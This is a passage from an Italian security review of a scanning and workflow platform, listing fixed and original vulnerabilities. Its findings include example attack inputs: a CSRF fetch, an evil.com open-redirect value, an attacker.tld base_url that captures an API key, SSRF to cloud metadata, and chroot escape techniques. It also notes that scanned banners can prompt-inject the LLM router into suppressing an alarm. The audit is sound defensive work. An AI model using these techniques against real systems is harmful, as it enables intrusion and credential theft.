  200 asset, scoperto sbagliato, andava avanti per ore anche su un host
  escluso.
- **Più istanze**: lo scatto di un trigger lo prende una sola istanza
  (UPDATE condizionata sulla riga del turno, rinnovata mentre i run
  girano), e lo stesso scatto non riparte con gli orologi un po' diversi.
- **Playbook**: l'export non porta ID, run, stato, finding né valori di
  segreti (la config nomina le variabili); l'import passa dalla stessa
  validazione della create. Le versioni tengono chi le ha salvate.

Aperti:

- ~~l'**ambito** è l'impronta dei valori con i default~~: chiuso, vedi
  [Team, ambiti e letture dei run](#team-ambiti-e-letture-dei-run);
- ~~i **ruoli valgono su tutto**~~: chiuso con i team, stessa sezione;
- le righe dell'inventario che esistevano prima degli stati sono
  `confirmed`, anche quelle create da un asset-meta-sync di arricchimento:
  conviene rivederle una volta dalla pagina Asset.

Come ripetere una review: [SECURITY-REVIEW.md](SECURITY-REVIEW.md).

## Riepilogo, confronto e pulizia dei run

Review indipendente (sola lettura, procedura di SECURITY-REVIEW.md) su
`/runs/:runId/summary`, `/runs/compare`, il filtro `run_id` dei finding e la
pulizia dell'output dei run vecchi. Nessun problema critico o alto.

Corretti:

- **Rilettura dell'output a ogni richiesta**: una pagina dei finding con
  `run_id` fa più richieste (lista, host, andamento) e ognuna rileggeva e
  decodificava tutto l'output dei nodi del run. Le impronte di un run
  concluso si tengono in memoria per gli ultimi 32 run; lo stato del run
  (esiste, concluso, potato) si rilegge sempre. Il filtro tiene al più
  10000 impronte, sotto il tetto di parametri di SQLite, Postgres e MySQL.
- **Riepilogo azzerato con più istanze**: la pulizia e il completamento dei
  riepiloghi arretrati scrivevano il riepilogo senza condizioni. Un'istanza
  poteva ricalcolarlo da un output appena potato da un'altra (zero finding,
  per sempre) o da un run ancora nella raccolta di fine run. Ora i lavori in
  background scrivono solo se il riepilogo manca e l'output c'è
  (UPDATE condizionata), e saltano i run aggiornati negli ultimi 10 minuti.
- **Documentazione**: il commento swag di `/findings/events` prometteva un
  `run_id` che l'handler non legge; tolto.
- **Filtro che allarga**: `run_id` aggiungeva il workflow del run a quelli
  già scelti; ora restringe (un run fuori dai workflow scelti non trova
  niente).

Verificati senza problemi: ruoli (tutte GET, del viewer come gli altri
run), errori del database dietro `internalError`, `run_id` che non si
risolve (run inesistente, potato, o da un chiamante che non lo risolve) non
trova niente invece di non filtrare, parametri e errori dei nodi con i
segreti mascherati come nelle altre risposte, nessun HTML né URL dai dati
nelle pagine nuove, run in attesa o in corso mai potati, pulizia idempotente
fra istanze.

~~Aperto: il riepilogo e il confronto leggono ancora tutto l'output dei nodi
del run~~: chiuso, vedi la sezione seguente.

## Team, ambiti e letture dei run

**Team** (`OIDC_TEAM_GROUP_PREFIX`, `services/accesso`). Chi entra con SSO e
non è admin lavora per team: vede e gestisce workflow e asset dei suoi team,
vede e lancia quelli comuni, e non vede quelli degli altri team né ciò che
ne deriva. Come si applica:

- **Per ID**: un middleware unico (`controller/perimetro.go`), dopo Guard,
  decide su ogni route con un parametro (`:id` dei workflow, dei finding,
  degli asset e delle approvazioni, `:runId`, `:triggerId`, `base` e
  `target` del confronto). Fuori perimetro la risposta è 404, come per una
  risorsa che non c'è; una modifica a una risorsa comune è 403. È
  fail-closed: una route con parametri che il middleware non conosce è
  rifiutata a chi lavora per team, così una route nuova non apre un buco.
- **Liste**: workflow, finding (lista, host, andamento, export, report,
  eventi), dashboard, triage in blocco, asset e approvazioni filtrano per i
  workflow (o gli asset) che l'accesso vede, con una sottoquery sui team. Il
  nome di un workflow fuori perimetro non entra nel report.
- **Assegnazione**: una risorsa nuova va nell'unico team di chi la crea, o
  in uno dei suoi se ne ha più d'uno; chi lavora per team non crea risorse
  comuni o di altri team e non sposta le sue.
- **Nodi interni**: il run porta il team del workflow (`runctx.Run.Team`).
  findings-report, sla-breaches, evidence-pack ed exposure-graph leggono
  finding, run, inventario e relazioni del team e dei comuni;
  asset-meta-sync non tocca asset di altri team né comuni e crea i nuovi
  nel team; i trigger sugli asset scelgono fra gli asset del team e i
  comuni (anche al ricontrollo prima di ogni run); gli host scoperti entrano
  nel team; i metadati degli asset passati ai plugin sono solo quelli
  visibili.
- **Fuori dai team** (403): `POST /api/plugins/execute`, `/api/audit`,
  `/api/metrics` e l'inventario di prima degli asset.

Review indipendente (sola lettura) prima del commit. Corretti:

- **Perimetro scavalcato con "+N"** (critico): il perimetro leggeva gli ID
  con `ParseUint` e, se non ci riusciva, lasciava rispondere il controller;
  i controller di workflow, run e trigger usano `strconv.Atoi`, che legge
  `+5` come 5. `GET|PUT|DELETE /api/workflows/+5` arrivava al workflow di un
  altro team. Ora un ID che non è fatto di sole cifre si ferma nel perimetro
  (404), anche in `base` e `target` del confronto.
- **Avvio in crash** (critico): il riallineamento degli ambiti usava
  `FindInBatches` con una struct diversa dal modello, e con 500 run o più in
  un workflow andava in panic, a ogni avvio. Ora pagina a mano sull'ID; un
  workflow o un run con parametri illeggibili non ferma gli altri, e
  salvare un workflow riallinea solo se la regola è cambiata.
- **Metadati degli asset di altri team** (medio): lista, dettaglio, host,
  report, dashboard e i filtri `owner`, `tag`, `criticality` mostravano (o
  lasciavano dedurre) proprietario, tag e criticità di un host che è asset
  di un altro team. Ora contano solo gli asset che l'accesso vede, anche in
  finding-events ed exposure-graph.
- **Workflow comuni come scorciatoia** (medio): un workflow comune gira con
  il perimetro pieno e i suoi risultati li vedono tutti; lanciato da un
  team con un findings-report o un evidence-pack dentro, avrebbe portato
  fuori i finding di tutti i team. Chi lavora per team non lancia (né
  riprende) un workflow comune con nodi che leggono i dati di tutti:
  findings-report, sla-breaches, evidence-pack, exposure-graph,
  asset-meta-sync.

Restano, per scelta:

- triage e commenti dei finding comuni sono di tutti i team, come la
  lettura; le approvazioni dei workflow comuni le decide un amministratore;
- creare un asset con un host che esiste già in un altro team risponde 409:
  dice che l'host è nell'inventario, non di chi è; e un host è asset di un
  solo team (chi lo registra per primo), anche se lo scansionano in due;
- un workflow comune (senza nodi che leggono i dati di tutti) lanciato da
  un team gira con i valori che il team sceglie, e i suoi finding sono
  comuni; un trigger sugli asset di un workflow comune sceglie fra tutti
  gli asset: i workflow comuni li scrive un amministratore apposta;
- i run e le approvazioni dei workflow comuni con un nodo che legge i dati
  di tutti (findings-report, sla-breaches, evidence-pack, exposure-graph,
  asset-meta-sync) non si vedono da chi lavora per team: il loro output
  porta i dati di tutti i team.

**Ambito** (`services/flow/ambiti.go`). L'impronta usa solo i parametri
segnati `target` (se ce ne sono) e i valori normalizzati: host e schema in
minuscolo, senza punto finale né porta di default, liste ordinate e senza
doppioni. Cambiare un'opzione o scrivere lo stesso host in un altro modo non
apre più un ambito nuovo con i finding del vecchio aperti. Quando la regola
cambia (all'avvio con `ScopeRev` diverso, o salvando un workflow) gli ambiti
dei run si ricalcolano e finding, stato e relazioni passano al nuovo in una
transazione. Dove il nuovo ambito ha già stato o relazioni di un nodo si
tengono quelle (sono una fotografia che il run successivo riscrive), così
l'indice unico dello stato non si rompe.

**Letture dei run**: riepilogo, confronto e filtro `run_id` leggono i nodi
senza l'output e prendono i finding del run da una memoria degli ultimi 32
run conclusi (al più 20000 finding per run): l'output di un run si legge una
volta, non a ogni apertura della pagina.

## Sessioni, token API e segreti dei team

Corretti in questo giro:

- **Ricontrollo delle sessioni** (`services/auth/service.go`): ogni
  `OIDC_REVALIDATE` (15 minuti) la sessione usa il refresh token del login,
  cifrato con AES-GCM e AAD legata alla sessione. Ruolo, team ed email
  verificata seguono l'IdP; un rinnovo rifiutato, un utente fuori dai gruppi
  o un'email non più ammessa chiudono la sessione. Il ricontrollo si
  prenota con un UPDATE condizionato su un contatore, così con più istanze
  e refresh token ruotati lo fa una sola. Se l'IdP non risponde la sessione
  resta (un IdP spento non fa uscire tutti) fino al giro dopo. Senza refresh
  token (scope `offline_access` mancante) il server lo dice nel log al primo
  login.
- **Logout presso l'IdP**: `end_session_endpoint` della discovery, solo
  `https://`, con `client_id`, `post_logout_redirect_uri` e l'ID token come
  hint.
- **Sessioni e token dalla console** (`/api/admin/sessions`,
  `/api/admin/api-keys`, solo admin, sempre nell'audit log). I token della
  console sono `operator` o `viewer`, mai admin, con scadenza obbligatoria
  (al più 366 giorni), sha256 nel database e, se per team, lo stesso
  perimetro di una persona del team.
- **Segreti dei team** (`PLUGIN_SECRET_TEAMS`): prima di ogni nodo di un
  workflow di un team l'host legge i campi `*_env` della config (a ogni
  profondità, il suffisso senza badare alle maiuscole, perché i plugin
  decodificano con `encoding/json`) e ferma il nodo se il segreto è legato
  ad altri team.
- **run_id** di un run di un altro team: lo stesso errore di un run che non
  c'è.
- **Run in corso durante un riallineamento degli ambiti**: finding, stato e
  relazioni rileggono l'ambito del run a ogni scrittura.
- **Inventario di prima degli stati**: gli host scritti da asset-meta-sync e
  mai toccati da una persona tornano `discovered` alla migrazione.

Review indipendente (sola lettura) dopo queste modifiche. Corretti:

- **`PLUGIN_SECRET_TEAMS` aggirabile** (alto): il controllo guardava solo le
  chiavi `_env` in minuscolo, i plugin accettano `password_ENV`. Ora il
  suffisso si confronta in minuscolo.
- **Open redirect dopo il login** (medio): `next=/\t/evil.com` arrivava nel
  `Location` e il browser, togliendo il TAB, andava su `//evil.com`. Ora un
  carattere di controllo o una `\` ovunque riportano a `/`.
- **Dati di tutti nei run comuni** (medio): i run e le approvazioni dei
  workflow comuni con nodi che leggono i dati di tutti erano leggibili da
  chi lavora per team. Ora 404.
- **Approvazioni comuni decise da un team** (medio-basso): ora le decide un
  amministratore.
- **Approvatori nominativi senza email verificata** (medio-basso): la
  sessione salva `email_verified`; un approvatore indicato nel nodo deve
  averla verificata.
- **`/metrics`** (basso): chi lavora per team riceveva i conteggi di tutti.
  Ora 403, come `/api/metrics`.
- **DoS del login** (basso): ogni `/auth/login` anonimo occupava un posto in
  memoria, al più 10000. Ora nonce, verifier e ritorno stanno nel cookie
  dello state, cifrati e con scadenza: nessun tetto da esaurire, e lo state
  vale anche fra istanze diverse.
- **CSP su `/docs`**: Swagger UI ha ora una CSP sua (script in linea, ma
  connessioni solo verso il server, niente frame).
- I riferimenti dei finding nella console diventano link solo se `http(s)`.

Restano:

- un host è asset di un solo team e il 409 ne rivela l'esistenza (vedi
  sopra); i run di un team aggiornano l'ultimo avvistamento di un asset di
  un altro;
- `POST /api/plugins/execute` esegue un plugin fuori da un workflow, senza
  i ganci del run (segreti dei team, mascheramento): è solo per chi vede
  tutto;
- le chiavi fisse dei provider LLM (`OPENAI_API_KEY`, `ANTHROPIC_API_KEY`)
  sono comuni a tutti i team;
- nessun elenco dei bersagli autorizzati applicato dall'host
  ([casi d'uso](CASI-D-USO.md), 28).

Il resto di questo documento è la review originale: descrive i problemi
come erano al commit `d81f379`.

## Critici

### S1 — Nessuna autenticazione, bind su tutte le interfacce

`routes/route_service_impl.go:43-112`, `main.go:38-39`.

Nessuna route ha autenticazione. Chiunque raggiunga `:8080` può:

- installare ed eseguire plugin (`/api/plugins/install`, `/install-repo`, `/execute`);
- usare il server per scansioni di rete;
- creare trigger cron;
- leggere i risultati;
- cancellare dati.

Combinato con S3 è **esecuzione di codice remota non autenticata**.

**Fix:**

- autenticazione via header (Bearer/API key, o OIDC) su `/api/*`;
- ruolo admin per install/uninstall/execute;
- default `127.0.0.1`;
- Swagger solo in dev.

### S2 — CSRF e DNS rebinding, anche con l'istanza solo su localhost

`ShouldBindJSON` ignora il Content-Type e non c'è controllo su `Origin`/`Host`.

Una pagina web visitata dall'operatore può fare un `fetch(..., {mode:'no-cors',
headers:{'Content-Type':'text/plain'}})` verso `127.0.0.1:8080/api/plugins/install-repo`.
È una simple request senza preflight, e il server la esegue.

**Fix:**

- rispondere 415 se il body non è `application/json`;
- allowlist di `Origin` e `Host`;
- autenticazione solo via header, mai via cookie.

### S3 — I plugin "untrusted" senza rootfs non hanno sandbox

`pluginhost/exec_linux.go:111-115`, `exec_other.go:10-21`, `subprocess_runner.go:137`.

L'isolamento forte (chroot e namespace) scatta solo se il plugin ha un
rootfs. Il rootfs è obbligatorio solo se il plugin *dichiara* `Requires`, e la
dichiarazione la scrive il plugin stesso.

Un plugin da `install-repo` senza `rootfs` gira come l'utente dello scanner,
con accesso a filesystem, DB, `.env` e rete.

Fuori da Linux, rlimit e namespace sono no-op e non c'è nessun avviso.

**Fix:**

- fail-closed: un plugin `untrusted` parte solo dentro un sandbox, sempre;
- su piattaforme senza namespace, rifiutarlo.

### S4 — Il sandbox con rootfs è evadibile: root con tutte le capability e solo chroot

`pluginhost/namespace_linux.go:18-23`, `sandbox_unix.go:20-27`, `exec_linux.go:74-88`, `136-146`.

Il chroot richiede root, e il plugin eredita uid 0 con tutte le capability
nel namespace utente iniziale. Mancano:

- `Credential` (uid/gid);
- drop delle capability;
- `no_new_privs`;
- seccomp;
- `pivot_root`;
- `CLONE_NEWUSER` e `CLONE_NEWNET`.

`/proc` è montato rw. L'evasione è immediata, per esempio:

- scrittura di `/proc/sys/kernel/core_pattern`;
- doppio chroot;
- `mknod` più mount;
- `init_module`.

**Fix:**

- user namespace con uid non privilegiato;
- drop di tutte le capability, `NoNewPrivs`, seccomp, `pivot_root`;
- `/proc/sys` in sola lettura, rootfs in sola lettura;
- netns con egress controllato.

In alternativa, delegare a nsjail, bubblewrap o gVisor.

## Alti

### S5 — Tutto l'ambiente dell'host passa ai plugin

`pluginhost/exec_linux.go:112,126,137`, `exec_other.go:19`, `helper/helper.go:23`.

`cmd.Env` è ereditato, e `.env` viene caricato nell'ambiente del processo.
Ogni plugin, chroot compreso, legge `DB_PASSWORD`, `MINIO_SECRET_KEY`,
`ANTHROPIC_API_KEY` e `OPENAI_API_KEY`.

**Fix:** ambiente minimo esplicito (PATH, LANG, TZ) e segreti in allowlist
per singolo plugin.

### S6 — `notify` legge e lascia uscire qualunque variabile d'ambiente

`plugins/notify/main.go:223-229`, `313-317`.

- Con `url_env: "DB_PASSWORD"` il segreto ricompare nel messaggio d'errore
  (`parse "<segreto>"`), che torna al client.
- Con `smtp_password_env` e un `smtp_host` dell'attaccante, il segreto arriva
  al suo server tramite AUTH PLAIN.

**Fix:**

- allowlist dei nomi (es. prefisso `NOTIFY_`);
- nessun valore negli errori;
- allowlist degli host SMTP e webhook.

**Stato**: chiuso con il [legame segreto-host](#legame-segreto-host): la password SMTP va solo agli host legati in `PLUGIN_SECRET_HOSTS`.

### S7 — `llm-router` manda `OPENAI_API_KEY` a una `base_url` arbitraria

`plugins/llm_router/main.go:245-276`.

Con `{"provider":"openai","base_url":"https://attacker.tld"}` l'attaccante
riceve l'header `Authorization: Bearer <chiave>`. Il corpo della risposta,
letto senza limite, viene riflesso nell'errore.

**Fix:**

- allegare la chiave solo verso la base URL configurata dall'operatore;
- `io.LimitReader` sulla risposta.

### S8 — SSRF

Le fonti sono quattro:

- `plugins/httpcall/main.go:102-141`: URL, metodo e header liberi, redirect
  seguiti, corpo fino a 4 MiB restituito. Arriva ai metadata cloud
  (`169.254.169.254`, credenziali IAM) e all'API locale stessa.
- `notify` e `reach`: varianti cieche.
- `install-repo` (`services/plugins/source.go:49-67`): accetta `file://`,
  host interni e `ssh://`, quest'ultimo usando l'ssh-agent del server.

**Fix:**

- dialer che blocca gli IP loopback, link-local e privati dopo la risoluzione
  DNS, riapplicato a ogni redirect;
- schema solo `https` per `install-repo`;
- reti interne raggiungibili solo con opt-in dell'operatore.

**Ambiti autorizzati (passo 6b di DESIGN-POLICY.md).** Oltre ai blocchi di
sempre, un'esecuzione di un plugin `net:private` di un team con il
controllo dei bersagli acceso riceve gli ambiti del team in
`Input.NetScope`, che scrive solo l'host. L'SDK (`plugincontract/serve`) li
imposta in netguard per la durata della chiamata (un subprocess serve una
chiamata alla volta), e il proxy netguard dell'esecuzione ne riceve una
copia sua. In `applica` il Dialer rifiuta un host fuori prima di risolverlo
(nome esatto o `*.dominio`, IP e reti); un nome autorizzato che si risolve
in un indirizzo non pubblico (privato, loopback, link-local, CGNAT, ULA)
passa solo se l'IP sta anche in una voce IP o rete, altrimenti un record
DNS diventerebbe movimento laterale verso la rete interna; un `net.Dialer`
passato a una libreria confronta l'IP risolto, e rifiuta un nome;
`netguard.PerNome` vale solo per gli IP che il plugin indica; in
`registra` la connessione parte e finisce nel log. Nessun host è sempre
ammesso tranne i resolver di sistema sulla porta 53 (per qualunque
connessione su quella porta, non solo per il client DNS). Restano fuori, per costruzione: le
connessioni che il plugin non apre con netguard (socket raw, strumenti che
ignorano il proxy, un `net.Dial` qualunque), un `.so` (in `applica` non
parte) e i plugin `raw_network` (in `applica` partono solo con il controllo
preventivo pulito). Chi ha lanciato il run si salva con il run
(`WorkflowRun.Lancio`): un workflow comune lanciato da chi lavora per team
resta controllato con gli ambiti dei suoi team anche nei nodi dopo
un'approvazione, che prima ripartivano senza controllo; i team sono quelli
del lancio, non si rileggono alla prosecuzione. Il controllo preventivo
legge la config come la leggono i plugin: le chiavi prendono i nomi dello
schema con il folding di `encoding/json` (`HOST`, `hoſt`), così anche i
nomi dei campi negli ingressi, e una config con altri dati dopo il primo
valore JSON (che un `json.Decoder` del plugin leggerebbe fino al primo) è
rifiutata; una config che la policy non legge rende la raccolta dei
bersagli incompleta, che in `applica` nega.

**Finestre temporali (passo 7 di DESIGN-POLICY.md).** Una regola `nega` con
`windows` vale solo in certe ore, e l'ora è quella dell'orologio del server
quando il nodo parte (o l'agente chiama uno strumento): un orologio sbagliato
sposta le finestre, quindi il server va tenuto in sincronia (NTP) come per i
link firmati. Il fuso è obbligatorio e i dati dei fusi sono nel binario
(`time/tzdata`), così una finestra non cambia con il fuso o i pacchetti della
macchina. Il nome del fuso va scritto esattamente (con le maiuscole, senza
`./` o `//`): macOS carica anche `europe/rome` o `Europe/ROME`, che su Linux
non esistono, e una regola scritta da un server non varrebbe sull'altro; il
server cerca il nome nelle cartelle e nello zip dei fusi distinguendo le
maiuscole, anche su un filesystem che non lo fa. `Etc/GMT±N` (segno
invertito), `Factory`, `posixrules` e le abbreviazioni come `EST` o `CET`
si rifiutano, `UTC` no. Una finestra illeggibile in una riga del DB, anche
una salvata prima con un fuso ora rifiutato, restringe (la regola vale
sempre, o con `outside_windows` si salta solo quella) e si logga con
`ATTENZIONE`. Le finestre
decidono solo se un nodo parte: un nodo già partito non si ferma quando una
finestra si apre.

### S9 — `go-git` v5.12.0 vulnerabile

Sono note CVE-2025-21613 (argument injection sul trasporto file) e
CVE-2025-21614 (DoS). **Fix:** aggiornare almeno alla 5.13.

### S10 — Upload: sovrascrittura e TOCTOU fra verifica e caricamento

`services/plugins/service.go:235-256`, `139-165`.

Il file di destinazione è `installDir/Base(filename)`, aperto con `O_TRUNC`
*prima* delle verifiche e cancellato se queste falliscono. Ne seguono due
attacchi:

- un upload con il nome di un plugin installato lo sovrascrive o lo cancella;
- due upload concorrenti con lo stesso nome possono far caricare in-process
  un `.so` diverso da quello la cui firma è stata verificata.

**Fix:**

- file temporaneo `O_EXCL`, verifica e caricamento dagli stessi byte;
- rename atomico verso un path content-addressed;
- nessun nome di file scelto dal client.

## Medi

| ID | Dove | Problema | Fix |
|---|---|---|---|
| S11 | `service.go:292-319,345` | `LoadEnabled` non ricontrolla checksum e firma al riavvio. Ogni `.so` in `PLUGIN_DIR` è trusted senza firma | Verificare prima di ogni load. Niente trust implicito da directory in produzione |
| S12 | `source.go:163-210` | `install-repo` compila sull'host con l'env completo. I symlink nel repo fanno leggere file del server al compilatore, e l'errore torna al client. Le build parallele non hanno limite | Build in sandbox senza rete né env, rifiuto dei symlink, semaforo, output generico |
| S13 | `rootfs.go:47-50,75-76` | `rootfs: "."` fa usare l'intera deps dir. Un plugin può scegliere il rootfs di un altro e trojanizzarlo. La copia del binario segue i symlink | Regex sul nome, rootfs legato a un plugin, `O_NOFOLLOW\|O_EXCL` |
| S14 | `subprocess_runner.go:211,261,280` | Le righe del protocollo stdio non hanno limite di dimensione: un plugin può mandare l'host in OOM. Lo stderr si blocca su righe oltre 1 MB | Lettore con tetto, poi kill del plugin |
| S15 | `flow/scheduler.go`, `flow/service.go` | Sui trigger cron: `@every 1s` è accettato, mancano quota e `SkipIfStillRunning`, il run non ha timeout. `Run` ignora `Enabled` e `Delete` non chiama unschedule | Intervallo minimo, quota, timeout per run e per nodo, controllo di `Enabled`, unschedule |
| S16 | `rlimit_linux.go` | Mancano NPROC, NOFILE e FSIZE. Il limite CPU è cumulativo su un processo persistente e i rlimit sono applicati dopo `Start` | cgroup v2 applicati prima dell'exec, `Pdeathsig` |
| S17 | `main.go:39`, controller | Il server non ha timeout (slowloris) e nessun body ha un limite di dimensione. `timeout_ms` è scelto dal client | `ReadHeaderTimeout`, `MaxBytesReader`, tetto al timeout |

## Bassi

- Agli errori del client tornano errori DB, percorsi e output di build. Un
  `repo_url` con credenziali finisce in chiaro nei log.
- Gin gira in debug mode, senza header di sicurezza (CSP, `X-Frame-Options`)
  e senza `SetTrustedProxies`.
- I default sono insicuri: Postgres con `sslmode=disable`, MinIO senza TLS,
  `.env` assente da `.gitignore`.
- La firma copre solo i byte del binario: non è legata a nome e versione e non
  c'è revoca. `plugin-sign keygen` sovrascrive le chiavi esistenti.
- `llm-router` è esposto a prompt injection dai banner scansionati, che
  possono sopprimere un allarme.
- Mancano tetti alle risorse dei plugin di scansione:
  - `port-scan`: `concurrency` e `retries` senza limite superiore;
  - `nmap-scan`: accetta CIDR `/0` e bufferizza lo stdout senza limite.
- Gli eseguibili installati da repository restano su disco dopo l'uninstall.

## Verificato senza problemi

- **SQL injection** nei filtri dinamici: chiusa. Direzione e colonna di sort
  sono in whitelist sullo schema GORM, i valori sono parametrizzati.
- **Command e option injection** in `nmap-scan`: impossibili. Il bersaglio è
  validato e passato dopo `--`, le opzioni sono tipizzate. go-git e `go build`
  non passano dalla shell.
- **Path traversal**:
  - upload: `filepath.Base`;
  - uninstall: controllo con `filepath.Rel`;
  - asset della console (`/assets/*`): `embed.FS`, percorso ripulito con `path.Clean`.
- **`template`**: niente `text/template`, solo sostituzione `{path}` senza funzioni.
- **XSS** nella console: React fa l'escape, non c'è HTML grezzo (nessun `dangerouslySetInnerHTML`).
- **Deserializzazione**: solo `encoding/json` tipizzato.
- **Zip-slip**: non applicabile, non c'è estrazione di archivi.

## Ordine consigliato di intervento

1. Autenticazione, bind su localhost, controllo di Content-Type e Origin (S1, S2).
2. Sandbox fail-closed con uid non privilegiato, drop delle capability e
   ambiente pulito (S3, S4, S5).
3. Allowlist per segreti e destinazioni di rete (S6, S7, S8), aggiornamento di go-git (S9).
4. Upload atomico e content-addressed, con verifica a ogni caricamento (S10, S11).
5. Limiti di risorse e timeout (S14–S17).
